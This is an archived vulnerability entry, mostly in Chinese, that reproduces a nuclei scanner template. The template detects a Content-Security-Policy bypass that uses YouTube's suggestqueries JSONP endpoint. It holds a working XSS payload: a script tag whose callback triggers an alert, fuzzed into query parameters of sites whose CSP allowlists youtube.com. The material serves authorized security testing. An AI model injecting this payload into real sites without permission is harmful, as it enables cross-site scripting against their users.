---
title: 'youtube-suggestqueries-csp-bypass: Content-Security-Policy Bypass - YouTube SuggestQueries'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Youtube
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/youtube-suggestqueries-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/uKFylvhTso_erNfYwEy4BV0gt2ayrgMZ55rlluoSamiymV-kB2_xtVF2wgDbQYW5ffd285OrFFCNp8rkP7uz6GaEdGHGY7dJqb51x7FSL1pL5Yy3iFMF9kYu4ZnPrGhNLwuAqc0
references:
- https://s4e.io/tools/youtube-suggestqueries-content-security-policy-bypass-scanner
- https://cve.imfht.com/poc_detail/65dda046fc5a4fc34e3210265617a3f155286d81
- https://nuclei-templates.com/vulnerability/dast/
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
- https://dev.to/adrienshen/hacking-together-your-own-youtube-suggest-api-c0o
---

# youtube-suggestqueries-csp-bypass: Content-Security-Policy Bypass - YouTube SuggestQueries

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uKFylvhTso_erNfYwEy4BV0gt2ayrgMZ55rlluoSamiymV-kB2_xtVF2wgDbQYW5ffd285OrFFCNp8rkP7uz6GaEdGHGY7dJqb51x7FSL1pL5Yy3iFMF9kYu4ZnPrGhNLwuAqc0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Youtube
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: youtube-suggestqueries-csp-bypass

info:
  name: Content-Security-Policy Bypass - YouTube SuggestQueries
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,youtube-suggestqueries,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "youtube.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: youtube_suggestqueries_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://suggestqueries-clients6.youtube.com/complete/search?client=youtube&q=$query&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "youtube_suggestqueries_csp_xss == true"
# digest: 4a0a00473045022001381c56bd8b6158373db5613c1b99f146debc6279d4f18107ce9376fb3fc995022100b0013e453f0eb5e27c27b2b149a97c5786d344a1228e0dea6effece754a739c8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_youtube-suggestqueries-csp-bypass-content-security-policy-bypass-youtube-suggestqueries.yaml`](../../pocs/2025/2025_youtube-suggestqueries-csp-bypass-content-security-policy-bypass-youtube-suggestqueries.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/youtube-suggestqueries-csp-bypass.yaml
- https://s4e.io/tools/youtube-suggestqueries-content-security-policy-bypass-scanner
- https://cve.imfht.com/poc_detail/65dda046fc5a4fc34e3210265617a3f155286d81
- https://nuclei-templates.com/vulnerability/dast/
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
- https://dev.to/adrienshen/hacking-together-your-own-youtube-suggest-api-c0o
